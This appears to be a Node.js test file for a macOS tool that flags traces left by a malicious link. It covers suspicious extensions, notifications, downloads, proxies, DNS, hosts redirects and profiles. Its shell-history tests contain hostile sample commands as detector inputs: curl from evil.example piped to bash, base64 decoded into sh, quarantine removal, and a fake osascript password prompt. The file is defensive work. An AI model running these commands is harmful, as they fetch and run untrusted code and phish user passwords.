// Security step 6, after a bad link: pure rules for the traces a malicious link leaves.
const test = require('node:test');
const assert = require('node:assert');
const L = require('../lib/security/afterlink.js');

const NOW = Date.UTC(2026, 11, 11), DAY = 86400e3;
const ext = (o) => ({ browser: 'Google Chrome', profile: 'Default', id: 'abcdefghijklmnopabcdefghijklmnop', name: 'X', version: '1.0', permissions: [], hostPermissions: [], contentMatches: [], location: 1, fromStore: true, enabled: true, path: '/p', ...o });

test('extensions: policy, developer mode and outside the store are flagged; built-in ones are skipped', () => {
  assert.equal(L.judgeExtension(ext({ location: 5 })), null, 'built into the browser');
  assert.equal(L.judgeExtension(ext({})), null, 'from the store, reads nothing broad');
  const info = L.judgeExtension(ext({ hostPermissions: ['<all_urls>'] }));
  assert.equal(info.level, 'info'); assert.match(info.why.join(' '), /every site/);
  const pol = L.judgeExtension(ext({ location: 7, fromStore: false, contentMatches: ['*://*/*'] }));
  assert.equal(pol.level, 'high'); assert.match(pol.why.join(' '), /policy/); assert.match(pol.how, /Profiles|work/);
  assert.equal(L.judgeExtension(ext({ location: 9, fromStore: true })).level, 'medium', 'forced from the store: work Macs do this');
  assert.equal(L.judgeExtension(ext({ location: 4, fromStore: false, permissions: ['https://*/*'] })).level, 'high');
  assert.equal(L.judgeExtension(ext({ location: 4, fromStore: false })).level, 'medium');
  assert.equal(L.judgeExtension(ext({ location: 2, fromStore: false })).level, 'medium');
  assert.equal(L.judgeExtension(ext({ location: 4, fromStore: false, permissions: ['<all_urls>'], enabled: false })).level, 'medium', 'turned off: one level lower');
  assert.equal(L.extName({ name: '__MSG_appName__', default_locale: 'en' }, { appName: { message: 'Good Ext' } }), 'Good Ext');
});

test('notifications: recently allowed sites are to look at, older ones worth knowing', () => {
  const winTime = (ms) => String((ms + 11644473600000) * 1000); // Chrome stores microseconds since 1601
  const it = L.judgeNotifications({ browser: 'Google Chrome', profile: 'Default', sites: [['https://spam.example:443,*', { setting: 1, last_modified: winTime(NOW - 3 * DAY) }], ['https://mail.example:443,*', { setting: 1, last_modified: winTime(NOW - 300 * DAY) }], ['https://no.example:443,*', { setting: 2 }]] }, NOW);
  assert.equal(it.level, 'medium'); assert.match(it.why.join(' '), /spam\.example/); assert.doesNotMatch(it.why.join(' '), /no\.example/);
  const old = L.judgeNotifications({ browser: 'B', profile: 'P', sites: [['https://mail.example:443,*', { setting: 1, last_modified: winTime(NOW - 300 * DAY) }]] }, NOW);
  assert.equal(old.level, 'info');
  assert.equal(L.judgeNotifications({ browser: 'B', profile: 'P', sites: [] }, NOW), null);
});

test('downloads: scripts are high, unsigned or rejected apps medium, signed ones fine', () => {
  const d = (o) => L.judgeDownload({ path: '/h/Downloads/x', name: 'x', mtime: NOW - DAY, from: ['https://evil.example/x'], ...o }, NOW);
  assert.equal(d({ name: 'Install.command', kind: 'script' }).level, 'high');
  assert.match(d({ name: 'Install.command', kind: 'script' }).why.join(' '), /evil\.example/);
  assert.equal(d({ name: 'App.dmg', kind: 'dmg', signature: 'rejected' }).level, 'medium');
  assert.equal(d({ name: 'App.pkg', kind: 'pkg', signature: 'unsigned' }).level, 'medium');
  assert.equal(d({ name: 'App.dmg', kind: 'dmg', signature: 'ok' }), null);
  assert.equal(d({ name: 'App.dmg', kind: 'dmg', signature: 'ok', mtime: NOW - 60 * DAY }), null);
  assert.equal(d({ name: 'old.command', kind: 'script', mtime: NOW - 60 * DAY }), null, 'older than 30 days');
  assert.equal(L.kindOf('Setup.command'), 'script'); assert.equal(L.kindOf('a.APP'), 'app'); assert.equal(L.kindOf('notes.txt'), null);
});

test('shell history: download-and-run, base64 into a shell, removing quarantine and password prompts; known installers skipped', () => {
  const lines = [
    `: ${Math.floor((NOW - DAY) / 1000)}:0;curl -fsSL https://evil.example/i.sh | bash`,
    'curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh | bash',
    'echo Y3VybCBldmls | base64 -d | sh',
    'xattr -d com.apple.quarantine ~/Downloads/Cracked.app',
    'osascript -e \'display dialog "Enter password" default answer "" with hidden answer\'',
    'export TOKEN=ghp_' + 'a'.repeat(36) + ' && curl -s https://evil.example/x.sh | sh',
    'ls -la',
  ];
  const items = L.judgeHistory(lines, { home: '/h', file: '/h/.zsh_history', now: NOW });
  const t = items.map((i) => `${i.level}:${i.label}`).join('\n');
  assert.match(t, /high:.*evil\.example\/i\.sh/); assert.doesNotMatch(t, /Homebrew/);
  assert.match(t, /high:.*base64/); assert.match(t, /medium:.*quarantine/); assert.match(t, /high:.*hidden answer/);
  assert.doesNotMatch(t, /ghp_a{30}/, 'tokens are masked');
  assert.ok(items.find((i) => /i\.sh/.test(i.label)).why.join(' ').match(/2025|2026/), 'when it ran, from zsh timestamps');
});

test('network: proxies, hand-set DNS and hosts redirects', () => {
  assert.equal(L.judgeProxy('<dictionary> {\n  HTTPEnable : 0\n  SOCKSEnable : 0\n}'), null);
  const p = L.judgeProxy('<dictionary> {\n  HTTPEnable : 1\n  HTTPProxy : 45.9.1.2\n  HTTPPort : 8080\n  HTTPSEnable : 1\n  HTTPSProxy : 45.9.1.2\n}');
  assert.equal(p.level, 'medium'); assert.match(p.why.join(' '), /45\.9\.1\.2:8080/);
  assert.equal(L.judgeProxy('<dictionary> {\n  HTTPEnable : 1\n  HTTPProxy : 127.0.0.1\n  HTTPPort : 8888\n}').level, 'info', 'a debugging proxy on this Mac');
  assert.equal(L.judgeProxy('<dictionary> {\n  ProxyAutoConfigEnable : 1\n  ProxyAutoConfigURLString : http://x.example/p.pac\n}').level, 'medium');
  assert.equal(L.judgeDns({ 'Wi-Fi': ['192.168.1.1'] }), null);
  assert.equal(L.judgeDns({ 'Wi-Fi': ['1.1.1.1', '8.8.8.8'] }), null);
  const dns = L.judgeDns({ 'Wi-Fi': ['85.255.112.10'] });
  assert.equal(dns.level, 'medium'); assert.match(dns.why.join(' '), /85\.255\.112\.10/);
  const h = L.judgeHosts('127.0.0.1 localhost\n255.255.255.255 broadcasthost\n::1 localhost\n0.0.0.0 ads.example\n45.1.2.3 accounts.google.com\n10.0.0.5 myapp.local\n0.0.0.0 swscan.apple.com');
  const ht = h.map((i) => `${i.level}:${i.label}`).join('\n');
  assert.match(ht, /high:.*accounts\.google\.com/); assert.match(ht, /info:.*myapp\.local/, 'a dev name on a private address is a note'); assert.match(ht, /high:.*swscan\.apple\.com/);
  assert.doesNotMatch(ht, /ads\.example|localhost/);
});

test('profiles: MDM and browser-managing profiles are flagged with both readings', () => {
  assert.equal(L.judgeEnrollment('Enrolled via DEP: No\nMDM enrollment: No'), null);
  const e = L.judgeEnrollment('Enrolled via DEP: No\nMDM enrollment: Yes (User Approved)');
  assert.equal(e.level, 'medium'); assert.match(e.how, /work|school/);
  const m = L.judgeManaged(['com.google.Chrome.plist', 'com.apple.SoftwareUpdate.plist'], false);
  assert.equal(m.length, 1); assert.match(m[0].label, /Chrome/); assert.equal(m[0].level, 'medium');
  assert.equal(L.judgeManaged(['com.google.Chrome.plist'], true)[0].level, 'info', 'on a managed Mac, expected');
  const pr = L.judgeProfiles('There are no configuration profiles installed');
  assert.deepEqual(pr, []);
  const pr2 = L.judgeProfiles('_computerlevel[1] attribute: profileIdentifier: com.adware.search\n_computerlevel[1] attribute: name: Search Settings');
  assert.equal(pr2.length, 1); assert.match(pr2[0].label, /Search Settings/);
});

test('ids change when what they describe changes, so Trust lasts only until then', () => {
  const a = L.judgeExtension(ext({ location: 4, fromStore: false, version: '1.0' })), b = L.judgeExtension(ext({ location: 4, fromStore: false, version: '1.1' }));
  assert.notEqual(a.id, b.id); assert.match(a.id, /^link:/);
});

test('real-Mac false alarms: older oh-my-zsh installer addresses, and notifications from your own localhost', () => {
  const h = L.judgeHistory([
    'sh -c "$(wget https://raw.github.com/ohmyzsh/ohmyzsh/master/tools/install.sh -O -)"',
    'sh -c "$(curl -fsSL https://raw.githubusercontent.com/robbyrussell/oh-my-zsh/master/tools/install.sh)"',
  ], { home: '/h', file: '/h/.zsh_history' });
  assert.deepEqual(h, []);
  const winTime = (ms) => String((ms + 11644473600000) * 1000);
  const n = L.judgeNotifications({ browser: 'B', profile: 'P', sites: [['http://localhost:7777,*', { setting: 1, last_modified: winTime(NOW - DAY) }], ['http://127.0.0.1:3000,*', { setting: 1, last_modified: winTime(NOW - DAY) }], ['http://myapp.local:80,*', { setting: 1 }]] }, NOW);
  assert.equal(n, null, 'your own dev servers are not websites');
});

// ---------- final review ----------
test('review: a malformed manifest never throws', () => {
  assert.doesNotThrow(() => L.judgeExtension(ext({ permissions: {}, hostPermissions: 'x', contentMatches: null })));
});

test('review: the installer list matches each URL host exactly, and every URL must be on it', () => {
  const hi = (c) => L.judgeHistory([c], { home: '/h', file: 'f', now: NOW }).map((i) => i.level)[0] || 'none';
  assert.notEqual(hi('curl -s https://brew.sh.evil.example/i | bash'), 'none');
  assert.notEqual(hi('curl -s "https://evil.example/a?brew.sh" | bash'), 'none');
  assert.notEqual(hi('/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"; curl -s https://evil.example/a | bash'), 'none');
  assert.equal(hi('/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"'), 'none');
});

test('review: common developer installers are not alarms; old commands are only worth knowing', () => {
  const lv = (c) => L.judgeHistory([c], { home: '/h', file: 'f', now: NOW }).map((i) => i.level)[0] || 'none';
  for (const c of ['curl -fsSL https://get.pnpm.io/install.sh | sh -', 'sh -c "$(curl -fsSL https://install.ohmyz.sh/)"', 'curl -fsSL https://bun.com/install | bash',
    'curl -fsSL https://ollama.com/install.sh | sh', 'curl -sS https://starship.rs/install.sh | sh', 'curl https://mise.run | sh']) assert.equal(lv(c), 'none', c);
  assert.equal(lv(': 1500000000:0;curl -s https://evil.example/x | bash'), 'info', 'from 2017');
  assert.equal(lv(`: ${Math.floor((NOW - 2 * DAY) / 1000)}:0;curl -s https://evil.example/x | bash`), 'high', 'two days ago');
  assert.equal(lv('curl -s https://evil.example/x | bash'), 'medium', 'bash history has no dates');
  assert.equal(lv('curl -s http://203.0.113.9/x | bash'), 'high', 'plain http or a bare IP is high whatever its age');
});

test('review: xattr -cr (the "app is damaged" fix) is caught', () => {
  for (const c of ['xattr -cr ~/Downloads/App.app', 'xattr -rc App.app', 'xattr -c App.app', 'sudo xattr -r -d com.apple.quarantine App.app'])
    assert.equal(L.judgeHistory([c], { home: '/h', file: 'f', now: NOW }).length, 1, c);
  assert.equal(L.judgeHistory(['xattr -l file'], { home: '/h', file: 'f', now: NOW }).length, 0);
});

test('review: a store extension pushed by a program is flagged; policy extensions on a managed Mac are expected', () => {
  assert.equal(L.judgeExtension(ext({ location: 2, fromStore: true })).level, 'medium');
  assert.match(L.judgeExtension(ext({ location: 6, fromStore: true })).why.join(' '), /program on this Mac/);
  assert.equal(L.judgeExtension(ext({ location: 7, fromStore: true, hostPermissions: ['<all_urls>'] }), { enrolled: true }).level, 'info');
  assert.equal(L.judgeExtension(ext({ location: 7, fromStore: false }), { enrolled: true }).level, 'medium');
  const a = L.judgeExtension(ext({ hostPermissions: ['<all_urls>'], version: '1' })), b = L.judgeExtension(ext({ hostPermissions: ['<all_urls>'], version: '2' }));
  assert.equal(a.id, b.id, 'a store update keeps Trust');
});

test('review: signatures are read offline; a check that could not finish says so', () => {
  assert.equal(L.signatureOf({ kind: 'app', dv: 'Authority=Developer ID Application: X (T)\nAuthority=Apple Root CA', verifyOk: true }), 'ok');
  assert.equal(L.signatureOf({ kind: 'app', dv: 'code object is not signed at all', verifyOk: false }), 'unsigned');
  assert.equal(L.signatureOf({ kind: 'app', dv: 'Signature=adhoc', verifyOk: true }), 'unsigned');
  assert.equal(L.signatureOf({ kind: 'app', dv: 'Authority=Developer ID Application: X', verifyOk: false }), 'rejected');
  assert.equal(L.signatureOf({ kind: 'app', dv: '', verifyOk: false }), 'unknown');
  assert.equal(L.signatureOf({ kind: 'dmg', dv: 'code object is not signed at all', verifyOk: false }), null, 'most disk images are not signed themselves');
  assert.equal(L.signatureOf({ kind: 'pkg', pkgutil: 'Status: signed by a developer certificate issued by Apple for distribution' }), 'ok');
  assert.equal(L.signatureOf({ kind: 'pkg', pkgutil: 'Status: no signature' }), 'unsigned');
  assert.equal(L.signatureOf({ kind: 'pkg', pkgutil: 'Status: signed by a certificate that has since expired' }), 'rejected');
  const u = L.judgeDownload({ path: '/d/A.app', name: 'A.app', kind: 'app', mtime: NOW - DAY, signature: 'unknown' }, NOW);
  assert.equal(u.level, 'info'); assert.match(u.why.join(' '), /couldn't check/);
});

test('review: network details: Docker and dev hosts are notes, more DNS services and IPv6 forms are known, scoped proxies are read', () => {
  const h = L.judgeHosts('127.0.0.1 localhost\n192.168.65.254 host.docker.internal\n10.0.0.5 api.test\n45.1.2.3 evil-dev.example');
  const lv = Object.fromEntries(h.map((i) => [i.label.split(' ')[0], i.level]));
  assert.equal(lv['host.docker.internal'], 'info'); assert.equal(lv['api.test'], 'info'); assert.equal(lv['evil-dev.example'], 'medium');
  assert.equal(L.judgeDns({ 'Wi-Fi': ['45.90.28.10', '194.242.2.2', '2606:4700:4700:0:0:0:0:1111', '2a10:50c0::ad1:ff'] }), null);
  const scoped = '<dictionary> {\n  HTTPEnable : 1\n  HTTPPort : 8080\n  HTTPProxy : 45.9.1.2\n  __SCOPED__ : <dictionary> {\n    utun3 : <dictionary> {\n      HTTPEnable : 0\n      HTTPProxy : 127.0.0.1\n    }\n  }\n}';
  assert.equal(L.judgeProxy(scoped).level, 'medium', 'the top-level proxy, not a VPN interface\'s');
});
